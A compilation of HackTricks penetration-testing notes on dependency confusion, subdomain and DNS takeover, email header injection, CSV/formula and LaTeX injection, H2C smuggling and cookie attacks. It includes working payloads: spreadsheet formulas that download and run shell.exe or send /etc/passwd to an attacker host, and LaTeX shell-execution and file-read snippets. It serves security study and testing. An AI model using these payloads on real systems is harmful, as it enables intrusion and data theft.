- Enumerate names: - Grep repos and CI configs for manifest/lock files and internal namespaces. - Look for organization-specific prefixes (e.g., `@company/*`, `company-*`, internal groupIds, NuGet ID patterns, private module paths for Go, etc.). - Check public registries for availability: - If the name is unregistered publicly, register it; if it exists, attempt subdependency hijacking by targeting internal transitive names. - Publish with precedence: - Choose a semver that “wins” (e.g., a very high version) or matches resolver rules. - Include minimal install-time execution where applicable (e.g., npm `preinstall`/`install`/`postinstall` scripts). For Python, prefer import-time execution paths, as wheels typically don’t execute arbitrary code on install. - Exfil control: - Ensure outbound is allowed from CI to your controlled endpoint; otherwise use DNS queries or error messages as a side-channel to prove code execution. > [!CAUTION] > Always get written authorization, use unique package names/versions for the engagement, and immediately unpublish or coordinate cleanup when testing concludes.

> Source: HackTricks

---

## Detection techniques

- **Find dangling DNS records**: look for CNAME/A/AAAA/ALIAS/ANAME records pointing to non-existent resources (deleted buckets, apps, pages, load balancers), and inspect `NS` referrals with the [parent-side lame-delegation procedure](#lame-ns-delegation--dns-provider-claim-sitting-ducks). - **Check provider error signatures**: match HTTP responses, TLS certs, or DNS errors to known takeover patterns (see can-i-take-over-xyz). - **Look for orphaned cloud assets**: verify S3/CloudFront, Azure Websites, GCP App Engine/Storage, GitHub Pages, Heroku, Fastly, Netlify, Vercel, Zendesk, Shopify, Atlassian, and similar services. - **Passive DNS and historical records**: old CNAMEs often reveal previously used third-party services that may still be vulnerable. - **Wildcard pitfalls**: confirm wildcard DNS vs. explicit records to avoid false positives and understand takeover amplification.

> Source: HackTricks

---

## Domain takeover

If an in-scope service still depends on a domain whose registration has expired, an authorized tester may be able to register it and demonstrate a **domain takeover**. The impact increases when applications send the domain sensitive data in URL parameters, redirects, or the `Referer` header.

> Source: HackTricks

---

## Lame NS delegation / DNS-provider claim ("Sitting Ducks")

A domain does not need to expire for its DNS to be taken over. In a **Sitting Ducks** scenario, the parent continues to delegate a registered domain or subzone to a third-party authoritative DNS provider, that provider no longer has an active zone for it, and the provider lets another account create the same zone on nameservers matching the parent delegation without strong ownership validation. An attacker can then publish arbitrary records without access to either the registrar or the victim's former DNS-provider account. This is different from registering an expired nameserver domain: the contested resource is the **hosted zone at the provider**. Read the referral from the **parent zone**, because a recursive `NS` query can return cached or child-side data. Then query every delegated server directly and look for an authoritative (`aa`) `SOA` response. `REFUSED`, `SERVFAIL`, timeouts, or an answer without `aa`/`SOA` indicate a broken delegation, but do **not** prove that the provider will allow the zone to be claimed. ```bash zone=delegated.example.com parent=example.com # use the TLD for a registrable-domain apex pns=$(dig +short "$parent" NS | head …
```

> Source: HackTricks

---

## Subdomain Takeover Generation via DNS Wildcard

When wildcard DNS is used, a queried name without a more specific matching record can resolve through the wildcard. The wildcard may provide an A/AAAA record or a CNAME. For example, if `*.testing.com` is wildcarded to `1.1.1.1`. Then, `not-existent.testing.com` will be pointing to `1.1.1.1`. However, if instead of pointing to an IP address, the sysadmin points it to a **third party service via CNAME**, like a **GitHub subdomain** for example (`sohomdatta1.github.io`). An attacker could **create his own third party page** (in GitHub in this case) and say that `something.testing.com` is pointing there. Because the **CNAME wildcard** will agree, the attacker will be able to **generate arbitrary subdomains for the domain of the victim pointing to his pages**. You can find an example of this vulnerability in the CTF write-up: [https://ctf.zeyu2001.com/2022/nitectf-2022/undocumented-js-api](https://ctf.zeyu2001.com/2022/nitectf-2022/undocumented-js-api)

> Source: HackTricks

---

## **Cookie Security and Browser Transparency**

Cookie impact depends on cookie scope. A host-only cookie for `example.com` is not sent to `taken.example.com`, while a cookie set with `Domain=example.com` is sent to matching subdomains. `HttpOnly` prevents JavaScript from reading a cookie but does not prevent the browser from attaching a domain-scoped cookie to a request to the compromised host. `Secure` only restricts the transport to HTTPS.

> Source: HackTricks

---

## **Emails and Subdomain Takeover**

Another aspect of subdomain takeover involves email services. Attackers can manipulate **MX records** to receive or send emails from a legitimate subdomain, enhancing the efficacy of phishing attacks.

> Source: HackTricks

---

## **Higher Order Risks**

Further risks include **NS delegation takeover**. If a parent zone delegates a domain or subdomain to an attacker-controlled or re-registerable nameserver, the attacker may answer authoritatively for that delegated namespace. Cached records and TTLs affect how quickly changes propagate.

> Source: HackTricks

---

## CNAME Record Vulnerability

Attackers may exploit dangling CNAME records that point to an external resource which has been deleted but can be claimed again. Provider-specific ownership validation can prevent the claim, so a dangling record is not automatically exploitable.

> Source: HackTricks

---

## CORS Bypass

It might be possible that every subdomain is allowed to access CORS resources from the main domain or other subdomains. This could be exploited by an attacker to **access sensitive information** abusing CORS requests.

> Source: HackTricks

---

## CSP Bypass

If a CSP directive such as `script-src` trusts the compromised subdomain or an overly broad wildcard, the attacker-controlled host may become a permitted script source and strengthen an injection flaw.

> Source: HackTricks

---

## CSRF - Same-Site Cookies bypass

A compromised subdomain is normally **same-site** with sibling hosts under the same registrable domain, although it is not same-origin. Therefore, `SameSite` alone may not block cross-origin requests initiated from that subdomain; correctly validated anti-CSRF tokens and Origin/Referer checks are still important.

> Source: HackTricks

---

## OAuth tokens redirect

If an OAuth client accepts the compromised subdomain in a `redirect_uri`, an attacker may be able to receive authorization codes or tokens sent to that URI.

> Source: HackTricks

---

## Hard Bounce Rate

Certain services, like AWS, implement a threshold known as the **Hard Bounce Rate**, typically set at 10%. This is a critical metric, especially for email delivery services. When this rate is exceeded, the service, such as AWS's email service, may be suspended or blocked. A **hard bounce** refers to an **email** that has been returned to the sender because the recipient's address is invalid or non-existent. This could occur due to various reasons, such as the **email** being sent to a non-existing address, a domain that isn't real, or the recipient server's refusal to accept **emails**. In the context of AWS, if you send 1000 emails and 100 of them result in hard bounces (due to reasons like invalid addresses or domains), this would mean a 10% hard bounce rate. Reaching or exceeding this rate can trigger AWS SES (Simple Email Service) to block or suspend your email sending capabilities. It's crucial to maintain a low hard bounce rate to ensure uninterrupted email service and maintain sender reputation. Monitoring and managing the quality of the email addresses in your mailing lists can significantly help in achieving this. For more detailed information, AWS's official …

> Source: HackTricks

---

## Change the body of the message

Inject a two-line feed, then write your message to change the body of the message.

```
From:sender@domain.com%0A%0AMy%20New%20%0Fake%20Message.
```

> Source: HackTricks

---

## Inject Cc and Bcc after sender argument

```
From:sender@domain.com%0ACc:recipient@domain.co,%0ABcc:recipient1@domain.com
```

The message will be sent to the recipient and recipient1 accounts.

> Source: HackTricks

---

## Inject Subject argument

```
From:sender@domain.com%0ASubject:This is%20Fake%20Subject
```

The fake subject will be added to the original subject and in some cases will replace it. It depends on the mail service behavior.

> Source: HackTricks

---

## Inject argument

```
From:sender@domain.com%0ATo:attacker@domain.com
```

The message will be sent to the original recipient and the attacker account.

> Source: HackTricks

---

## PHP mail() function exploitation

```bash
# The function has the following definition: php --rf mail Function [ <internal:standard> function mail ] { - Parameters [5] { Parameter #0 [ <required> $to ] Parameter #1 [ <required> $subject ] Parameter #2 [ <required> $message ] Parameter #3 [ <optional> $additional_headers ] Parameter #4 [ <optional> $additional_parameters ] } }
```

> Source: HackTricks

---

## Differences in the implementation of /usr/sbin/sendmail

**sendmail** interface is **provided by the MTA email software** (Sendmail, Postfix, Exim etc.) installed on the system. Although the **basic functionality** (such as -t -i -f parameters) remains the **same** for compatibility reasons, **other functions and parameters** vary greatly depending on the MTA installed. Here are a few examples of different man pages of sendmail command/interface: - Sendmail MTA: http://www.sendmail.org/\~ca/email/man/sendmail.html - Postfix MTA: http://www.postfix.org/mailq.1.html - Exim MTA: https://linux.die.net/man/8/eximReferences Depending on the **origin of the sendmail** binary different options have been discovered to abuse them and l**eak files or even execute arbitrary commands**. Check how in [**https://exploitbox.io/paper/Pwning-PHP-Mail-Function-For-Fun-And-RCE.html**](https://exploitbox.io/paper/Pwning-PHP-Mail-Function-For-Fun-And-RCE.html)

> Source: HackTricks

---

## The 5th parameter ($additional_parameters)

This section is going to be based on **how to abuse this parameter supposing that an attacker controls it**. This parameter is going to be added to the command line PHP will be using to invoke the binary sendmail. However, it will be sanitised with the function `escapeshellcmd($additional_parameters)`. An attacker can **inject extract parameters for sendmail** in this case.

> Source: HackTricks

---

## Inject in the e-mail name

> [!CAUTION] > Note that if you manage to create an account in a service with an arbitrary domain name (like Github, Gitlab, CloudFlare Zero trust...) and verify it receiving the verification email in your mail address, you might be able to access sensitive locations of the victim company

> Source: HackTricks

---

## Email Encoding

… oded string without initial A>?=hi@example.com # base64 =?utf-8?b?QUJD?=hi@example.com # bas64 + utf-7 =?utf-7?q?<utf-7 encoded string in base64>?=hi@example.com #punycode x@xn--svg/-9x6 → x@<svg/ ``` Payloads: - Github: `=?x?q?collab=40psres.net=3e=00?=foo@example.com` - Note the encoded `@` as =40, the encoded `>` as `=3e` and `null` as `=00` - It'll send the verification email to `collab@psres.net` - Zendesk: `"=?x?q?collab=22=40psres.net=3e=00==3c22x?="@example.com` - Same trick as before but adding some regular quote at the beginning and encoded qoute `=22` before the encoded `@` and then starting and close some qoutes before the next email to fix the syntax used internally by Zendesk - It'll send the verification email to `collab@psres.net` - Gitlab: `=?x?q?collab=40psres.net_?=foo@example.com` - Note the use of the underscore as a space to separate address - It'll send the verification email to `collab@psres.net` - Punycode: Using Punycode it was possible to inject a tag `
```

> Source: HackTricks

---

## IPs

You can also use IPs as domain named between square brackets: - john.doe@\[127.0.0.1] - john.doe@\[IPv6:2001:db8::1]

> Source: HackTricks

---

## Ignored parts of an email

The symbols: **+, -** and **{}** in rare occasions can be used for tagging and ignored by most e-mail servers - E.g. john.doe+intigriti@example.com → john.doe@example.com **Comments between parentheses ()** at the beginning or the end will also be ignored - E.g. john.doe(intigriti)@example.com → john.doe@example.com

> Source: HackTricks

---

## Reply-To

You can send an email using _**From: company.com**_ and _**Replay-To: attacker.com**_ and if any **automatic reply** is sent due to the email was sent **from** an **internal address** the **attacker** may be able to **receive** that **response**.

> Source: HackTricks

---

## Account-Takeover

If a **SSO service** allows you to **create an account without verifying the given email address** (like **salesforce**) and then you can use that account to **login in a different service** that **trusts** salesforce, you could access any account.\ _Note that salesforce indicates if the given email was or not verified but so the application should take into account this info._

> Source: HackTricks

---

## XSS

Some services like **github** or **salesforce allows** you to create an **email address with XSS payloads on it**. If you can **use this providers to login on other services** and this services **aren't sanitising** correctly the email, you could cause **XSS**.

> Source: HackTricks

---

## Google Sheets for Out-of-Band (OOB) Data Exfiltration

Google Sheets offers functions that can be exploited for OOB data exfiltration: - **CONCATENATE**: Appends strings together - `=CONCATENATE(A2:E2)` - **IMPORTXML**: Imports data from structured data types - `=IMPORTXML(CONCAT("http://<attacker IP:Port>/123.txt?v=", CONCATENATE(A2:E2)), "//a/a10")` - **IMPORTFEED**: Imports RSS or ATOM feeds - `=IMPORTFEED(CONCAT("http://<attacker IP:Port>//123.txt?v=", CONCATENATE(A2:E2)))` - **IMPORTHTML**: Imports data from HTML tables or lists - `=IMPORTHTML (CONCAT("http://<attacker IP:Port>/123.txt?v=", CONCATENATE(A2:E2)),"table",1)` - **IMPORTRANGE**: Imports a range of cells from another spreadsheet - `=IMPORTRANGE("https://docs.google.com/spreadsheets/d/[Sheet_Id]", "sheet1!A2:E2")` - **IMAGE**: Inserts an image into a cell - `=IMAGE("https://<attacker IP:Port>/images/srpr/logo3w.png")`

> Source: HackTricks

---

## Info

If your **input** is being **reflected** inside **CSV file**s (or any other file that is probably going to be opened by **Excel**), you maybe able to put Excel **formulas** that will be **executed** when the user **opens the file** or when the user **clicks on some link** inside the excel sheet. > [!CAUTION] > Nowadays **Excel will alert** (several times) the **user when something is loaded from outside the Excel** in order to prevent him to from malicious action. Therefore, special effort on Social Engineering must be applied to he final payload.

> Source: HackTricks

---

## Local File Inclusion (LFI) in LibreOffice Calc

LibreOffice Calc can be used to read local files and exfiltrate data. Here are some methods: - Reading the first line from the local `/etc/passwd` file: `='file:///etc/passwd'#$passwd.A1` - Exfiltrating the read data to an attacker-controlled server: `=WEBSERVICE(CONCATENATE("http://<attacker IP>:8080/",('file:///etc/passwd'#$passwd.A1)))` - Exfiltrating more than one line: `=WEBSERVICE(CONCATENATE("http://<attacker IP>:8080/",('file:///etc/passwd'#$passwd.A1)&CHAR(36)&('file:///etc/passwd'#$passwd.A2)))` - DNS exfiltration (sending read data as DNS queries to an attacker-controlled DNS server): `=WEBSERVICE(CONCATENATE((SUBSTITUTE(MID((ENCODEURL('file:///etc/passwd'#$passwd.A19)),1,41),"%","-")),".<attacker domain>"))`

> Source: HackTricks

---

## RCE

**Check the** [**original post**](https://notsosecure.com/data-exfiltration-formula-injection-part1) **for further details.** In specific configurations or older versions of Excel, a feature called Dynamic Data Exchange (DDE) can be exploited for executing arbitrary commands. To leverage this, the following settings must be enabled: - Navigate to File → Options → Trust Center → Trust Center Settings → External Content, and enable **Dynamic Data Exchange Server Launch**. When a spreadsheet with the malicious payload is opened (and if the user accepts the warnings), the payload is executed. For example, to launch the calculator application, the payload would be:

```markdown
=cmd|' /C calc'!xxx
```

Additional commands can also be executed, such as downloading and executing a file using PowerShell:

```bash
=cmd|' /C powershell Invoke-WebRequest "http://www.attacker.com/shell.exe" -OutFile "$env:Temp\shell.exe"; Start-Process "$env:Temp\shell.exe"'!A1
```

> Source: HackTricks

---

## [Wordlist](https://github.com/payloadbox/csv-injection-payloads)

```
DDE ("cmd";"/C calc";"!A0")A0 @SUM(1+9)*cmd|' /C calc'!A0 =10+20+cmd|' /C calc'!A0 =cmd|' /C notepad'!'A1' =cmd|'/C powershell IEX(wget attacker_server/shell.exe)'!A0 =cmd|'/c rundll32.exe \\10.0.0.1\3\2\1.dll,0'!_xlbgnm.A1
```

> Source: HackTricks

---

## LaTeX Injection

Usually the servers that will find on the internet that **convert LaTeX code to PDF** use **`pdflatex`**.\ This program uses 3 main attributes to (dis)allow command execution: - **`--no-shell-escape`**: **Disable** the `\write18{command}` construct, even if it is enabled in the texmf.cnf file. - **`--shell-restricted`**: Same as `--shell-escape`, but **limited** to a 'safe' set of **predefined** **commands (**On Ubuntu 16.04 the list is in `/usr/share/texmf/web2c/texmf.cnf`). - **`--shell-escape`**: **Enable** the `\write18{command}` construct. The command can be any shell command. This construct is normally disallowed for security reasons. However, there are other ways to execute commands, so to avoid RCE it's very important to use `--shell-restricted`.

> Source: HackTricks

---

## Command execution <a href="#command-execution" id="command-execution"></a>

The input of the command will be redirected to stdin, use a temp file to get it.

```bash
\immediate\write18{env > output} \input{output} \input{|"/bin/hostname"} \input{|"extractbb /etc/passwd > /tmp/b.tex"} # allowed mpost command RCE \documentclass{article}\begin{document} \immediate\write18{mpost -ini "-tex=bash -c (id;uname${IFS}-sm)>/tmp/pwn" "x.mp"} \end{document} # If mpost is not allowed there are other commands you might be able to execute ## Just get the version \input{|"bibtex8 --version > /tmp/b.tex"} ## Search the file pdfetex.ini \input{|"kpsewhich pdfetex.ini > /tmp/b.tex"} ## Get env var value \input{|"kpsewhich -expand-var=$HOSTNAME > /tmp/b.tex"} ## Get the value of shell_escape_commands without needing to read pdfetex.ini \input{|"kpsewhich --var-value=shell_escape_commands > /tmp/b.tex"}
```

If you get any LaTex error, consider using base64 to get the result without bad characters

```bash
\immediate\write18{env | base64 > test.tex} \input{text.tex}
```

```bash
\input|ls|base4 \input{|"/bin/hostname"}
```

> Source: HackTricks

---

## Read file <a href="#read-file" id="read-file"></a>

You might need to adjust injection with wrappers as \[ or $.

```bash
\input{/etc/passwd} \include{password} # load .tex file \lstinputlisting{/usr/share/texmf/web2c/texmf.cnf} \usepackage{verbatim} \verbatiminput{/etc/passwd}
```

> Source: HackTricks

---

## Read multiple lined file

```bash
\newread\file \openin\file=/etc/passwd \loop\unless\ifeof\file \read\file to\fileline \text{\fileline} \repeat \closein\file
```

> Source: HackTricks

---

## Read single lined file

```bash
\newread\file \openin\file=/etc/issue \read\file to\line \text{\line} \closein\file
```

> Source: HackTricks

---

## Write file <a href="#write-file" id="write-file"></a>

```bash
\newwrite\outfile \openout\outfile=cmd.tex \write\outfile{Hello-world} \closeout\outfile
```

> Source: HackTricks

---

## Manipulating gRPC‑Web payloads

… gRPC‑Web uses Content-Type: application/grpc-web-text as a base64‑wrapped gRPC frame stream for browser compatibility. You can decode/modify/encode frames to tamper with fields, flip flags, or inject payloads. Use the [gprc-coder](https://github.com/nxenon/grpc-pentest-suite) tool (and its Burp extension) to speed up round‑trips.

> Source: HackTricks

---

## Manual with gRPC‑Web Coder Burp Suite Extension

You can use gRPC‑Web Coder Burp Suite Extension in [gRPC‑Web Pentest Suite](https://github.com/nxenon/grpc-pentest-suite) which is easier. You can read the installation and usage instruction in its repo.

> Source: HackTricks

---

## Quick protocol recap and attack surface

- Transport: gRPC‑Web speaks a browser‑compatible variant of gRPC over HTTP/1.1 or HTTP/2 via a proxy (Envoy/APISIX/grpcwebproxy/etc.). Only unary and server‑streaming calls are supported. - Content-Types you will see: - application/grpc-web (binary framing) - application/grpc-web-text (base64-encoded framing for HTTP/1.1 streaming) - Framing: every message is prefixed with a 5‑byte gRPC header (1‑byte flags + 4‑byte length). In gRPC‑Web, trailers (grpc-status, grpc-message, …) are sent inside the body as a special frame: first byte with MSB set (0x80) followed by a length and a HTTP/1.1‑style header block. - Common request headers: x-grpc-web: 1, x-user-agent: grpc-web-javascript/…, grpc-timeout, grpc-encoding. Responses expose grpc-status/grpc-message via trailers/body frames and often via Access-Control-Expose-Headers for browsers. - Security‑relevant middleware often present: - Envoy grpc_web filter and gRPC‑JSON transcoder (HTTP<->gRPC bridge) - Nginx/APISIX gRPC‑Web plugins - CORS policies on the proxy What this means for attackers: - You can craft requests by hand (binary or base64 text), or let tooling generate/encode them. - CORS mistakes on the proxy can allow …

> Source: HackTricks

---

## Check CORS behavior (preflight + response)

- Preflight:

```bash
curl -i -X OPTIONS https://host.tld/pkg.svc.v1.Service/Method \ -H 'Origin: https://evil.tld' \ -H 'Access-Control-Request-Method: POST' \ -H 'Access-Control-Request-Headers: content-type,x-grpc-web,x-user-agent,grpc-timeout'
```

- A vulnerable setup often reflects arbitrary Origin and sends Access-Control-Allow-Credentials: true, allowing cross‑site authenticated calls. Also check Access-Control-Expose-Headers includes grpc-status, grpc-message (many deployments expose these for client libs). For generic techniques to abuse CORS, check [CORS - Misconfigurations & Bypass](cors-bypass.md).

> Source: HackTricks

---

## Easiest: buf curl (speaks gRPC‑Web natively)

- List methods via reflection (if enabled):

```bash
# list methods (uses reflection) buf curl --protocol grpcweb https://host.tld --list-methods
```

- Call a method with JSON input, auto‑handling gRPC‑Web framing and headers:

```bash
buf curl --protocol grpcweb \ -H 'Origin: https://example.com' \ -d '{"field":"value"}' \ https://host.tld/pkg.svc.v1.Service/Method
```

- If reflection is disabled, provide a schema/descriptor set with --schema or point to local .proto files. See buf help curl.

> Source: HackTricks

---

## Raw with curl (manual headers + framed body)

For binary mode (application/grpc-web), send a framed payload (5‑byte prefix + protobuf message). For text mode, base64‑encode the framed payload.

```bash
# Build a protobuf message, then gRPC-frame it (1 flag byte + 4 length + msg) # Example using protoscope to compose/edit the message and base64 for grpc-web-text protoscope -s msg.txt | python3 grpc-coder.py --encode --type grpc-web-text | \ tee body.b64 curl -i https://host.tld/pkg.svc.v1.Service/Method \ -H 'Content-Type: application/grpc-web-text' \ -H 'X-Grpc-Web: 1' \ -H 'X-User-Agent: grpc-web-javascript/0.1' \ --data-binary @body.b64
```

Tip: Force base64/text mode with application/grpc-web-text when HTTP/1.1 intermediaries break binary streaming.

> Source: HackTricks

---

## HTTP/2 Over Cleartext (H2C) <a href="#http2-over-cleartext-h2c" id="http2-over-cleartext-h2c"></a>

H2C, or **HTTP/2 over cleartext**, can be negotiated by upgrading an HTTP/1.1 connection to the HTTP/2 binary protocol. Both HTTP/1.1 and HTTP/2 can use persistent connections; the security-relevant change is that, after the upgrade, subsequent HTTP/2 streams may pass through a proxy-created tunnel. The crux of the smuggling issue arises with the use of a **reverse proxy**. Ordinarily, the proxy processes and forwards each HTTP request and returns the backend response. When it accepts an `Upgrade`, however, it may switch to blindly forwarding bytes between the client and backend. A compliant H2C upgrade request includes these three headers:

```
Upgrade: h2c HTTP2-Settings: AAMAAABkAARAAAAAAAIAAAAA Connection: Upgrade, HTTP2-Settings
```

The vulnerability arises when, after upgrading a connection, the reverse proxy ceases to manage individual requests, assuming its job of routing is complete post-connection establishment. Exploiting H2C Smuggling allows for circumvention of reverse proxy rules applied during request processing, such as path-based routing, authentication, and WAF processing, assuming an H2C connection is successfully initiated.

> Source: HackTricks

---

## Exploitation <a href="#exploitation" id="exploitation"></a>

Not all proxies forward the headers required for a compliant H2C upgrade. The tested default configurations of AWS ALB/CLB, NGINX, and Apache Traffic Server blocked the compliant form. Also test the noncompliant `Connection: Upgrade` variant, which omits `HTTP2-Settings` from the `Connection` header, because some proxy/backend combinations process it differently. > [!CAUTION] > Irrespective of the specific **path** designated in the `proxy_pass` URL (e.g., `http://backend:9999/socket.io`), the established connection defaults to `http://backend:9999`. This allows for interaction with any path within that internal endpoint, leveraging this technique. Consequently, the specification of a path in the `proxy_pass` URL does not restrict access. The tools [**h2csmuggler by BishopFox**](https://github.com/BishopFox/h2csmuggler) and [**h2csmuggler by assetnote**](https://github.com/assetnote/h2csmuggler) facilitate attempts to **circumvent proxy-imposed protections** by establishing an H2C connection, thereby enabling access to resources shielded by the proxy. For additional information on this vulnerability, particularly concerning NGINX, refer to [**this detailed …

> Source: HackTricks

---

## Vulnerable Proxies <a href="#vulnerable-proxies" id="vulnerable-proxies"></a>

The vulnerability depends on how the reverse proxy handles `Upgrade` and `Connection`. The cited research found the following proxies forwarded the relevant headers by default in the tested configurations: - HAProxy - Traefik - Nuster Conversely, the following services did not forward both headers by default in the tested configurations, but an unsafe configuration can still pass them through: - AWS ALB/CLB - NGINX - Apache - Squid - Varnish - Kong - Envoy - Apache Traffic Server

> Source: HackTricks

---

## Websocket Smuggling

WebSocket smuggling creates a tunneled connection through a proxy whose frontend and backend disagree about whether a WebSocket upgrade succeeded. The tunnel can bypass path or authentication controls enforced only by the frontend.

> Source: HackTricks

---

## Cookie Attributes

Cookies come with several attributes that control their behavior in the user's browser. Here’s a rundown of these attributes in a more passive voice:

> Source: HackTricks

---

## Domain

The hosts to receive a cookie are specified by the `Domain` attribute. By default, this is set to the host that issued the cookie, not including its subdomains. However, when the `Domain` attribute is explicitly set, it encompasses subdomains as well. This makes the specification of the `Domain` attribute a less restrictive option, useful for scenarios where cookie sharing across subdomains is necessary. For instance, setting `Domain=mozilla.org` makes cookies accessible on its subdomains like `developer.mozilla.org`.

> Source: HackTricks

---

## Expires and Max-Age

The expiry date of a cookie is determined by the `Expires` attribute. Conversely, the `Max-age` attribute defines the time in seconds until a cookie is deleted. **Opt for `Max-age` as it reflects more modern practices.**

> Source: HackTricks

---

## Ordering Rules

When two cookies bear the same name, the one chosen for sending is based on: - The cookie matching the longest path in the requested URL. - The most recently set cookie if the paths are identical.

> Source: HackTricks

---

## Path

A specific URL path that must be present in the requested URL for the `Cookie` header to be sent is indicated by the `Path` attribute. This attribute considers the `/` character as a directory separator, allowing for matches in subdirectories as well.

> Source: HackTricks

---

## Cookies Attacks

If a custom cookie contains sensitive data check it (specially if you are playing a CTF), as it might be vulnerable.

> Source: HackTricks

---

## Cross-Site Request Forgery (CSRF)

This attack forces a logged-in user to execute unwanted actions on a web application in which they're currently authenticated. Attackers can exploit cookies that are automatically sent with every request to the vulnerable site.

> Source: HackTricks

---

## Decoding and Manipulating Cookies

Sensitive data embedded in cookies should always be scrutinized. Cookies encoded in Base64 or similar formats can often be decoded. This vulnerability allows attackers to alter the cookie's content and impersonate other users by encoding their modified data back into the cookie.

> Source: HackTricks

---

## Empty Cookies

(Check further details in the[original research](https://blog.ankursundara.com/cookie-bugs/)) Browsers permit the creation of cookies without a name, which can be demonstrated through JavaScript as follows:

```js
document.cookie = "a=v1" document.cookie = "=test value;" // Setting an empty named cookie document.cookie = "b=v2"
```

The result in the sent cookie header is `a=v1; test value; b=v2;`. Intriguingly, this allows for the manipulation of cookies if an empty name cookie is set, potentially controlling other cookies by setting the empty cookie to a specific value:

```js
function setCookie(name, value) { document.cookie = `${name}=${value}` } setCookie("", "a=b") // Setting the empty cookie modifies another cookie's value
```

This leads to the browser sending a cookie header interpreted by every web server as a cookie named `a` with a value `b`.

> Source: HackTricks

---

## Chrome Bug: Unicode Surrogate Codepoint Issue

In Chrome, if a Unicode surrogate codepoint is part of a set cookie, `document.cookie` becomes corrupted, returning an empty string subsequently:

```js
document.cookie = "\ud800=meep"
```

This results in `document.cookie` outputting an empty string, indicating permanent corruption.

> Source: HackTricks

---

## Cookie Injection Vulnerabilities

(Check further details in the[original research](https://blog.ankursundara.com/cookie-bugs/)) The incorrect parsing of cookies by servers, notably Undertow, Zope, and those using Python's `http.cookie.SimpleCookie` and `http.cookie.BaseCookie`, creates opportunities for cookie injection attacks. These servers fail to properly delimit the start of new cookies, allowing attackers to spoof cookies: - Undertow expects a new cookie immediately after a quoted value without a semicolon. - Zope looks for a comma to start parsing the next cookie. - Python's cookie classes start parsing on a space character. This vulnerability is particularly dangerous in web applications relying on cookie-based CSRF protection, as it allows attackers to inject spoofed CSRF-token cookies, potentially bypassing security measures. The issue is exacerbated by Python's handling of duplicate cookie names, where the last occurrence overrides earlier ones. It also raises concerns for `__Secure-` and `__Host-` cookies in insecure contexts and could lead to authorization bypasses when cookies are passed to back-end servers susceptible to spoofing.

> Source: HackTricks

---

## Cookie Smuggling Due to Parsing Issues

(Check further details in the[original research](https://blog.ankursundara.com/cookie-bugs/)) Several web servers, including those from Java (Jetty, TomCat, Undertow) and Python (Zope, cherrypy, web.py, aiohttp, bottle, webob), mishandle cookie strings due to outdated RFC2965 support. They read a double-quoted cookie value as a single value even if it includes semicolons, which should normally separate key-value pairs:

```
RENDER_TEXT="hello world; JSESSIONID=13371337; ASDF=end";
```

> Source: HackTricks

---

## Public-key cookie forgery when decryption is treated as authentication

Some products misuse asymmetric crypto for bearer cookies: they **encrypt** cookie contents with a certificate-related keypair and later treat **successful private-key decryption** as proof the cookie is authentic. If the plaintext is not protected with a **signature, MAC, or AEAD tag**, anyone who knows the **public key** can forge arbitrary cookies offline. Typical exploitation pattern: - Identify which cookie or POST parameter carries the auth blob. - Check whether the server exposes the matching public key via **TLS certificate reuse**, **JWKS**, a downloadable certificate, or any other public trust store. - Recreate the expected plaintext structure (user, role/domain, host ID, client OS/IP, timestamp, lifetime, etc.). - Encrypt it with each candidate **public key**, encode it as expected, and replay it. If the server only checks that decryption succeeds and the fields parse, authentication is bypassed. **GlobalProtect authentication override** is a practical example of this anti-pattern. When **authentication override cookies** are enabled, the portal/gateway accepts `portal-userauthcookie` or `portal-prelogonuserauthcookie` in a POST to `/ssl-vpn/login.esp`. If the …

> Source: HackTricks

---

## Session Donation

Here, the attacker convinces the victim to use the attacker's session cookie. The victim, believing they are logged into their own account, will inadvertently perform actions in the context of the attacker's account. For session-donation variants involving a controlled or XSS-affected subdomain, see the cookie-tossing technique below:

> Source: HackTricks

---

## Session Fixation

In this scenario, an attacker tricks a victim into using a specific cookie to log in. If the application does not assign a new cookie upon login, the attacker, possessing the original cookie, can impersonate the victim. This technique relies on the victim logging in with a cookie supplied by the attacker. If you found XSS on a subdomain or control a subdomain, review the related cookie-tossing technique:

> Source: HackTricks

---

## Session Hijacking

This attack involves stealing a user's cookie to gain unauthorized access to their account within an application. By using the stolen cookie, an attacker can impersonate the legitimate user.

> Source: HackTricks

---

## Bypassing cookie-name blocklists

In the RFC2109 it's indicated that a **comma can be used as a separator between cookie values**. And also it's possible to add **spaces and tabs before an after the equal sign**. Therefore a cookie like `$Version=1; foo=bar, abc = qux` doesn't generate the cookie `"foo":"bar, admin = qux"` but the cookies `foo":"bar"` and `"admin":"qux"`. Notice how 2 cookies are generated and how admin got removed the space before and after the equal sign.

> Source: HackTricks

---

## Bypassing value analysis with cookie splitting

Finally different backdoors would join in a string different cookies passed in different cookie headers like in:

```
GET / HTTP/1.1 Host: example.com Cookie: param1=value1; Cookie: param2=value2;
```

Which could allow to bypass a WAF like in this example:

```
Cookie: name=eval('test// Cookie: comment') Resulting cookie: name=eval('test//, comment') => allowed
```

> Source: HackTricks

---

## Bypassing value analysis with quoted-string encoding

This parsing indicate to unescape escaped values inside the cookies, so "\a" becomes "a". This can be useful to bypass WAFS as: - `eval('test') => forbidden` - `"\e\v\a\l\(\'\t\e\s\t\'\)" => allowed`

> Source: HackTricks

---

## [JWT Cookies](../hacking-jwt-json-web-tokens.md)

Click on the previous link to access a page explaining possible flaws in JWT. JSON Web Tokens (JWT) used in cookies can also present vulnerabilities. For in-depth information on potential flaws and how to exploit them, accessing the linked document on hacking JWT is recommended.

> Source: HackTricks

---

## HttpOnly

The `HttpOnly` flag prevents **client-side JavaScript** from reading the cookie through APIs such as `document.cookie`.

> Source: HackTricks

---

## **Bypasses**

- If a page **returns cookies in the response body** (for example, a **phpinfo()** page), XSS may fetch that page and steal the reflected cookie despite `HttpOnly`. - This could be Bypassed with **TRACE** **HTTP** requests as the response from the server (if this HTTP method is available) will reflect the cookies sent. This technique is called **Cross-Site Tracking**. - This technique is avoided by **modern browsers by not permitting sending a TRACE** request from JS. However, some bypasses to this have been found in specific software like sending `\r\nTRACE` instead of `TRACE` to IE6.0 SP2. - Another way is the exploitation of zero/day vulnerabilities of the browsers. - It's possible to **overwrite HttpOnly cookies** by performing a Cookie Jar overflow attack: - It's possible to use [**Cookie Smuggling**](#cookie-smuggling) attack to exfiltrate these cookies - If any server-side endpoint echoes the raw session ID in the HTTP response (e.g., inside HTML comments or a debug block), you can bypass HttpOnly by using an XSS gadget to fetch that endpoint, regex the secret, and exfiltrate it. Example XSS payload pattern: ```js // Extract content between ... const re = /([\s\S]*?)/; …
```

> Source: HackTricks

---

## Secure

The request will **only** send the cookie in an HTTP request only if the request is transmitted over a secure channel (typically **HTTPS**).

